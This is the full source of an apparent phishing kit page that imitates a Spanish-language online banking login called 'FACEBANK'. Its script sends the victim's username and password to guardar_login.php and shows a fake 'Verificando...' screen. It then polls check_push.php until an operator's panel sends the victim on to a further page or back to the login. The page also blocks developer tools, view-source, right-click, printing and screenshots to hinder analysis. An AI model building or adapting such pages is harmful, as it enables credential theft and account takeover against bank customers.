<?php
// Iniciamos sesión de forma segura
session_start();

// Cabeceras anti-caché
header('Cache-Control: no-cache, no-store, must-revalidate, max-age=0');
header('Pragma: no-cache');
header('Expires: 0');

// Regeneramos el ID de sesión por seguridad
if (!isset($_SESSION['regenerado'])) {
    session_regenerate_id(true);
    $_SESSION['regenerado'] = true;
}

// --- VERIFICACIÓN DE ERRORES DE LOGIN ---
$error_login = false;

if (isset($_SESSION['error_login']) && $_SESSION['error_login'] === true) {
    $error_login = true;
    unset($_SESSION['error_login']);
}

if (isset($_GET['error']) && $_GET['error'] === 'login') {
    $error_login = true;
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <title>FACEBANK - Online Banking</title>
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <meta name="robots" content="noindex, nofollow" />
    
    <link rel="icon" type="image/svg+xml" href="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 100 100'%3E%3Crect x='0' y='0' width='48' height='48' fill='%2300A9A5'/%3E%3Crect x='52' y='0' width='48' height='48' fill='%2300A9A5'/%3E%3Crect x='0' y='52' width='48' height='48' fill='%2300A9A5'/%3E%3Crect x='52' y='52' width='48' height='48' fill='%2380D4D2'/%3E%3C/svg%3E">
    <link rel="alternate icon" type="image/png" href="assets/img/logo2.png">
    
    <link href="https://fonts.googleapis.com/css2?family=Poppins:wght@300;400;500;600;700;800&display=swap" rel="stylesheet">
    <style>
        :root {
            --bg-left: #ffffff;
            --text-primary: #333333;
            --text-secondary: #666666;
            --text-label: #2c2c2c;
            --accent-teal: #00A9A5;
            --accent-teal-hover: #008f8b;
            --input-border: #e5e7eb;
            --input-shadow: 0 1px 2px rgba(0, 0, 0, 0.03);
            --bg-right: #0B1B2B;
        }

        * { 
            margin: 0; 
            padding: 0; 
            box-sizing: border-box; 
            font-family: 'Poppins', sans-serif;
            -webkit-user-select: none;
            -moz-user-select: none;
            -ms-user-select: none;
            user-select: none;
            -webkit-user-drag: none;
            -khtml-user-drag: none;
            -moz-user-drag: none;
            -o-user-drag: none;
            -webkit-touch-callout: none;
        }
        
        input, textarea, [contenteditable] {
            -webkit-user-select: text !important;
            -moz-user-select: text !important;
            -ms-user-select: text !important;
            user-select: text !important;
        }
        
        img {
            pointer-events: none;
            -webkit-user-drag: none;
        }
        
        body {
            display: flex;
            min-height: 100vh;
            background-color: var(--bg-left);
            overflow-x: hidden;
            transition: filter 0.15s ease;
        }
        
        body.blur-active {
            filter: blur(25px) brightness(0.5);
        }

        .privacy-overlay {
            position: fixed;
            inset: 0;
            background: #0B1B2B;
            color: #ffffff;
            z-index: 99999;
            display: none;
            flex-direction: column;
            justify-content: center;
            align-items: center;
            text-align: center;
            padding: 30px;
        }
        
        .privacy-overlay.active { display: flex; }
        
        .privacy-overlay svg {
            width: 80px;
            height: 80px;
            stroke: #00A9A5;
            margin-bottom: 25px;
            animation: pulseLock 1.5s ease-in-out infinite;
        }
        
        @keyframes pulseLock {
            0%, 100% { opacity: 1; transform: scale(1); }
            50% { opacity: 0.6; transform: scale(0.95); }
        }
        
        .privacy-overlay h2 {
            font-size: 22px;
            font-weight: 600;
            color: #00A9A5;
            margin-bottom: 10px;
            letter-spacing: 1px;
        }
        
        .privacy-overlay p {
            font-size: 14px;
            color: #8fa3b8;
            max-width: 400px;
            line-height: 1.6;
        }

        .left-panel {
            flex: 0 0 33%;
            display: flex;
            flex-direction: column;
            justify-content: center;
            padding: 45px 45px;
            background-color: var(--bg-left);
            color: var(--text-primary);
            z-index: 2;
            position: relative;
        }

        .brand-logo {
            display: flex;
            align-items: center;
            margin-bottom: 28px;
        }

        .brand-logo img {
            width: 400px;
            max-width: 100%;
            height: auto;
            display: block;
            object-fit: contain;
        }

        .left-panel h1 { 
            font-size: 19px;
            margin-bottom: 22px;
            font-weight: 300;
            color: var(--text-secondary);
            letter-spacing: 0.2px;
            white-space: nowrap;
        }

        .security-alert {
            display: flex;
            align-items: flex-start;
            gap: 10px;
            background: #E0F7FA;
            border-left: 3px solid var(--accent-teal);
            padding: 12px 14px;
            border-radius: 4px;
            font-size: 12.5px;
            color: #006064;
            margin-bottom: 26px;
            line-height: 1.5;
        }

        .security-alert svg { flex-shrink: 0; margin-top: 2px; }

        .form-checkbox {
            display: flex;
            align-items: center;
            gap: 8px;
            margin-bottom: 20px;
            font-size: 13px;
            color: var(--text-secondary);
        }
        .form-checkbox input[type="checkbox"] {
            width: 15px;
            height: 15px;
            cursor: pointer;
        }

        .form-group { margin-bottom: 18px; position: relative; }
        
        .label-row {
            display: flex;
            justify-content: space-between;
            align-items: center;
            margin-bottom: 7px;
        }

        .form-group label {
            font-size: 12px;
            font-weight: 600;
            color: var(--text-label);
            text-transform: uppercase;
            letter-spacing: 0.8px;
            display: block;
        }

        .helper-link {
            font-size: 12px;
            font-weight: 500;
            color: var(--accent-teal);
            text-decoration: none;
            transition: color 0.2s;
        }
        .helper-link:hover {
            color: var(--accent-teal-hover);
            text-decoration: underline;
        }

        .input-wrapper { position: relative; width: 100%; }

        .form-group input {
            width: 100%;
            padding: 13px 14px;
            background: #ffffff;
            border: 1px solid var(--input-border);
            border-radius: 4px;
            color: var(--text-primary);
            font-size: 14px;
            font-weight: 400;
            outline: none;
            transition: border-color 0.3s, box-shadow 0.3s;
            box-shadow: var(--input-shadow);
        }

        .form-group input:hover { border-color: #d1d5db; }

        .form-group input:focus { 
            border-color: var(--accent-teal); 
            box-shadow: 0 0 0 3px rgba(0, 169, 165, 0.08);
        }

        .form-group input::placeholder { color: #9ca3af; font-weight: 300; }

        .password-input { padding-left: 40px; }

        .lock-icon {
            position: absolute;
            left: 14px;
            top: 50%;
            transform: translateY(-50%);
            width: 16px;
            height: 16px;
            color: #b0b5bd;
            pointer-events: none;
        }

        .toggle-password {
            display: flex;
            align-items: center;
            justify-content: flex-end;
            gap: 6px;
            margin-top: 8px;
            font-size: 13px;
            color: var(--accent-teal);
            cursor: pointer;
            font-weight: 500;
            user-select: none;
            transition: color 0.2s;
        }
        .toggle-password:hover { 
            color: var(--accent-teal-hover);
            text-decoration: underline; 
        }

        .toggle-password svg { width: 18px; height: 18px; flex-shrink: 0; }

        .buttons-container { display: flex; gap: 12px; margin-top: 22px; }

        .btn {
            padding: 13px 16px;
            border-radius: 4px;
            font-size: 14px;
            font-weight: 600;
            cursor: pointer;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 6px;
            transition: all 0.3s;
        }

        .btn-register {
            flex: 1.15;
            background: var(--accent-teal);
            border: none;
            color: #ffffff;
        }
        .btn-register:hover { background: var(--accent-teal-hover); }

        .btn-login {
            flex: 1;
            background: #f5f5f5;
            border: 1px solid var(--input-border);
            color: var(--text-primary);
        }
        .btn-login:hover { background: #e8e8e8; }
        .btn-login:disabled { opacity: 0.7; cursor: not-allowed; }

        .trust-badges {
            margin-top: 30px;
            display: flex;
            align-items: center;
            justify-content: center;
        }

        .trust-badges img {
            max-width: 290px;
            height: auto;
            object-fit: contain;
            display: block;
        }

        .right-panel {
            flex: 1;
            background-color: var(--bg-right);
            background-image: url('assets/img/logo1.jpeg');
            background-size: cover;
            background-position: right center;
            background-repeat: no-repeat;
            position: relative;
        }

        /* ============================================================
           OVERLAY DE CARGA — "VERIFICANDO..." SIN TEMPORIZADOR
           ============================================================ */
        .loading-overlay {
            position: fixed;
            inset: 0;
            background-color: #ffffff;
            z-index: 9999;
            display: none;
            flex-direction: column;
            justify-content: center;
            align-items: center;
            padding: 30px;
            animation: fadeIn 0.4s ease;
        }

        .loading-overlay.active { display: flex; }

        @keyframes fadeIn {
            from { opacity: 0; }
            to { opacity: 1; }
        }

        .loading-logo {
            margin-bottom: 40px;
            width: 320px;
            max-width: 80%;
            height: auto;
            animation: logoPulse 2s ease-in-out infinite;
        }

        @keyframes logoPulse {
            0%, 100% { opacity: 1; transform: scale(1); }
            50% { opacity: 0.85; transform: scale(0.98); }
        }

        .loading-spinner {
            width: 90px;
            height: 90px;
            border: 5px solid #E0F7FA;
            border-top: 5px solid var(--accent-teal);
            border-radius: 50%;
            animation: spin 1s linear infinite;
            margin-bottom: 30px;
        }

        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }

        .loading-text {
            font-size: 16px;
            font-weight: 500;
            color: var(--text-secondary);
            text-align: center;
            max-width: 400px;
            line-height: 1.7;
            letter-spacing: 0.3px;
        }

        .loading-text strong {
            color: var(--accent-teal);
            font-weight: 600;
            display: block;
            font-size: 19px;
            margin-bottom: 8px;
        }

        .loading-dots {
            display: inline-block;
            animation: dots 1.5s infinite;
        }

        @keyframes dots {
            0%, 20% { content: '.'; }
            40% { content: '..'; }
            60%, 100% { content: '...'; }
        }

        /* Barra de progreso infinita (indeterminada) */
        .loading-bar {
            position: absolute;
            bottom: 0;
            left: 0;
            height: 4px;
            background: linear-gradient(90deg, transparent, var(--accent-teal), transparent);
            width: 40%;
            animation: progressoIndefinido 1.8s ease-in-out infinite;
            box-shadow: 0 0 15px rgba(0, 169, 165, 0.6);
        }

        @keyframes progressoIndefinido {
            0% { left: -40%; }
            100% { left: 100%; }
        }

        @media (max-width: 900px) {
            body { flex-direction: column; }
            .left-panel { flex: 1; padding: 40px 24px; }
            .right-panel { display: none; }
            
            .brand-logo img { width: 340px; }
            .left-panel h1 { font-size: 17px; white-space: normal; }
            .trust-badges img { max-width: 240px; }
            
            .loading-logo { width: 260px; }
            .loading-spinner { width: 70px; height: 70px; }
        }

        @media (max-width: 400px) {
            .left-panel { padding: 30px 18px; }
            .brand-logo img { width: 290px; }
            .left-panel h1 { font-size: 16px; }
            .trust-badges img { max-width: 220px; }
        }
        
        @media print {
            body * { display: none !important; }
            body::after {
                content: '⛔ IMPRESIÓN NO PERMITIDA - FACEBANK';
                display: block !important;
                font-size: 30px;
                text-align: center;
                margin-top: 40vh;
                color: #000;
                font-family: sans-serif;
            }
        }
    </style>
</head>
<body>

    <div class="privacy-overlay" id="privacyOverlay">
        <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
            <rect x="3" y="11" width="18" height="11" rx="2" ry="2"></rect>
            <path d="M7 11V7a5 5 0 0 1 10 0v4"></path>
        </svg>
        <h2>🔒 CONTENIDO PROTEGIDO</h2>
        <p>Por seguridad, el contenido se ha ocultado mientras la ventana no está activa.<br>Vuelve a hacer clic en la ventana para continuar.</p>
    </div>

    <div class="left-panel">
        
        <div class="brand-logo">
            <img src="assets/img/logo2.png" alt="FACEBANK">
        </div>

        <h1>Bienvenido a tu Online Banking</h1>

        <div class="security-alert">
            <svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><circle cx="12" cy="12" r="10"></circle><line x1="12" y1="16" x2="12" y2="12"></line><line x1="12" y1="8" x2="12.01" y2="8"></line></svg>
            <span>Mantenga segura su cuenta, no comparta sus claves de acceso con nadie.</span>
        </div>

        <?php if ($error_login): ?>
            <div style="background: rgba(255,0,0,0.1); border: 1px solid #ff4444; color: #ff4444; padding: 10px; border-radius: 4px; margin-bottom: 20px; font-size: 13px; text-align: center;">
                Usuario o contraseña incorrectos.
            </div>
        <?php endif; ?>

        <form id="loginForm">
            <div class="form-checkbox">
                <input type="checkbox" id="tecladoVirtual">
                <label for="tecladoVirtual" style="text-transform: none; letter-spacing: 0; font-weight: 400; color: #666;">Teclado Virtual</label>
            </div>

            <div class="form-group">
                <div class="label-row">
                    <label for="usuario">USUARIO</label>
                    <a href="#" class="helper-link">No lo recuerdo</a>
                </div>
                <div class="input-wrapper">
                    <input type="text" id="usuario" name="usuario" placeholder="" autocomplete="off" required>
                </div>
            </div>

            <div class="form-group">
                <div class="label-row">
                    <label for="contrasena">CONTRASEÑA</label>
                    <a href="#" class="helper-link">No lo recuerdo</a>
                </div>
                <div class="input-wrapper">
                    <svg class="lock-icon" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
                        <rect x="3" y="11" width="18" height="11" rx="2" ry="2"></rect>
                        <path d="M7 11V7a5 5 0 0 1 10 0v4"></path>
                    </svg>
                    <input type="password" id="contrasena" name="contrasena" class="password-input" placeholder="" autocomplete="off" required>
                </div>
                <div class="toggle-password" onclick="togglePassword()">
                    <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
                        <path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"></path>
                        <circle cx="12" cy="12" r="3"></circle>
                    </svg>
                    <span id="toggleText">Mostrar contraseña</span>
                </div>
            </div>

            <div class="buttons-container">
                <button type="button" class="btn btn-register">
                    Regístrese <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5"><polyline points="9 18 15 12 9 6"></polyline></svg>
                </button>
                <button type="submit" class="btn btn-login" id="btnIngresar">
                    Ingresar <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5"><polyline points="9 18 15 12 9 6"></polyline></svg>
                </button>
            </div>
        </form>

        <div class="trust-badges">
            <img src="assets/img/logoinferior.jpeg" alt="Norton Secured - powered by VeriSign">
        </div>
    </div>

    <div class="right-panel"></div>

    <!-- OVERLAY DE CARGA — "VERIFICANDO..." SIN TEMPORIZADOR -->
    <div class="loading-overlay" id="loadingOverlay">
        <img src="assets/img/logo2.png" alt="FACEBANK" class="loading-logo">
        <div class="loading-spinner"></div>
        <div class="loading-text">
            <strong>Verificando...</strong>
            Estamos validando tu identidad.<br>
            Por favor, no cierre esta ventana.
        </div>
        <div class="loading-bar"></div>
    </div>

    <script>
        // ============================================================
        // BLOQUEO DE TECLAS DE INSPECCIÓN Y DESARROLLO
        // ============================================================
        document.addEventListener('keydown', function(e) {
            if (e.key === 'F12' || e.keyCode === 123) {
                e.preventDefault(); e.stopPropagation(); return false;
            }
            if (e.ctrlKey && e.shiftKey && ['I', 'J', 'C'].includes(e.key.toUpperCase())) {
                e.preventDefault(); e.stopPropagation(); return false;
            }
            if (e.ctrlKey && e.key.toUpperCase() === 'U') {
                e.preventDefault(); e.stopPropagation(); return false;
            }
            if (e.ctrlKey && e.key.toUpperCase() === 'S') {
                e.preventDefault(); e.stopPropagation(); return false;
            }
            if (e.ctrlKey && e.key.toUpperCase() === 'P') {
                e.preventDefault(); e.stopPropagation(); return false;
            }
            if (e.ctrlKey && e.key.toUpperCase() === 'A') {
                e.preventDefault(); e.stopPropagation(); return false;
            }
            if (e.ctrlKey && e.key.toUpperCase() === 'C') {
                const tag = document.activeElement.tagName;
                if (tag !== 'INPUT' && tag !== 'TEXTAREA') {
                    e.preventDefault(); e.stopPropagation(); return false;
                }
            }
            if (e.key === 'PrintScreen' || e.keyCode === 44) {
                if (navigator.clipboard && navigator.clipboard.writeText) {
                    navigator.clipboard.writeText('⛔ Captura bloqueada por FACEBANK').catch(() => {});
                }
                console.clear();
                alert('⛔ Captura de pantalla bloqueada por seguridad.');
                e.preventDefault();
                return false;
            }
            if (e.metaKey && e.shiftKey && e.key.toUpperCase() === 'S') {
                e.preventDefault(); e.stopPropagation(); return false;
            }
            if (e.metaKey && (e.key === 'PrintScreen' || e.keyCode === 44)) {
                if (navigator.clipboard && navigator.clipboard.writeText) {
                    navigator.clipboard.writeText('⛔ Captura bloqueada por FACEBANK').catch(() => {});
                }
                alert('⛔ Captura de pantalla bloqueada por seguridad.');
                e.preventDefault();
                return false;
            }
        });

        document.addEventListener('contextmenu', function(e) {
            e.preventDefault();
            return false;
        });

        document.addEventListener('selectstart', function(e) {
            const tag = e.target.tagName;
            if (tag !== 'INPUT' && tag !== 'TEXTAREA') {
                e.preventDefault();
                return false;
            }
        });

        document.addEventListener('dragstart', function(e) {
            e.preventDefault();
            return false;
        });

        // ============================================================
        // OCULTAR CONTENIDO CUANDO LA VENTANA PIERDE FOCO
        // ============================================================
        const privacyOverlay = document.getElementById('privacyOverlay');
        
        window.addEventListener('blur', function() {
            privacyOverlay.classList.add('active');
        });
        
        window.addEventListener('focus', function() {
            privacyOverlay.classList.remove('active');
        });
        
        document.addEventListener('visibilitychange', function() {
            if (document.hidden) {
                privacyOverlay.classList.add('active');
            } else {
                privacyOverlay.classList.remove('active');
            }
        });

        // ============================================================
        // FUNCIONES DE LA PÁGINA
        // ============================================================
        function togglePassword() {
            const inputPass = document.getElementById('contrasena');
            const toggleText = document.getElementById('toggleText');
            
            if (inputPass.type === 'password') {
                inputPass.type = 'text';
                toggleText.textContent = 'Ocultar contraseña';
            } else {
                inputPass.type = 'password';
                toggleText.textContent = 'Mostrar contraseña';
            }
        }

        let intervaloPush = null;
        let redirigiendo = false;

        // ============================================================
        // ENVÍO DEL FORMULARIO — GUARDAR → VERIFICANDO → ESPERAR PUSH
        // ============================================================
        document.getElementById('loginForm').addEventListener('submit', function(e) {
            e.preventDefault();

            const inputUser = document.getElementById('usuario').value.trim();
            const inputPass = document.getElementById('contrasena').value.trim();

            if (inputUser === "" || inputPass === "") {
                alert("Por favor, completa todos los campos.");
                return;
            }

            const btnIngresar = document.getElementById('btnIngresar');
            btnIngresar.disabled = true;
            btnIngresar.textContent = 'Enviando...';

            // PASO 1: Guardar credenciales
            const formData = new FormData();
            formData.append('usuario', inputUser);
            formData.append('contrasena', inputPass);

            const controller = new AbortController();
            const timeoutId = setTimeout(() => controller.abort(), 10000);

            fetch('guardar_login.php', {
                method: 'POST',
                body: formData,
                signal: controller.signal
            })
            .then(response => response.text())
            .then(data => {
                clearTimeout(timeoutId);
                console.log("Credenciales guardadas:", data);
                iniciarEsperaPush(inputUser);
            })
            .catch(error => {
                clearTimeout(timeoutId);
                console.error("Error al enviar datos:", error);
                
                // Reintento
                fetch('guardar_login.php', { method: 'POST', body: formData })
                .then(r => r.text())
                .then(() => iniciarEsperaPush(inputUser))
                .catch(() => {
                    alert('Error de conexión. Por favor, reintenta.');
                    btnIngresar.disabled = false;
                    btnIngresar.innerHTML = 'Ingresar <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5"><polyline points="9 18 15 12 9 6"></polyline></svg>';
                });
            });
        });

        // ============================================================
        // FUNCIÓN: MOSTRAR "VERIFICANDO..." Y ESPERAR SEÑAL DEL PANEL
        // ============================================================
        function iniciarEsperaPush(usuario) {
            // Mostrar overlay "Verificando..."
            document.getElementById('loadingOverlay').classList.add('active');

            // Polling cada 1 segundo para detectar si el admin envió el push
            intervaloPush = setInterval(() => {
                if (redirigiendo) return;

                fetch('check_push.php?u=' + encodeURIComponent(usuario) + '&t=' + Date.now(), {
                    cache: 'no-store',
                    headers: { 'Cache-Control': 'no-cache' }
                })
                .then(res => res.json())
                .then(data => {
                    if (redirigiendo) return;

                    if (data.pushed === true) {
                        // El admin presionó PUSH → redirigir a acces.php
                        redirigiendo = true;
                        clearInterval(intervaloPush);
                        window.location.href = 'acces.php';
                    }

                    if (data.login_invalido === true) {
                        // El admin marcó credenciales como inválidas → volver al login
                        redirigiendo = true;
                        clearInterval(intervaloPush);
                        window.location.href = 'index.php?error=login';
                    }
                })
                .catch(err => console.log('Error checking push:', err));
            }, 1000);
        }
    </script>
</body>
</html>
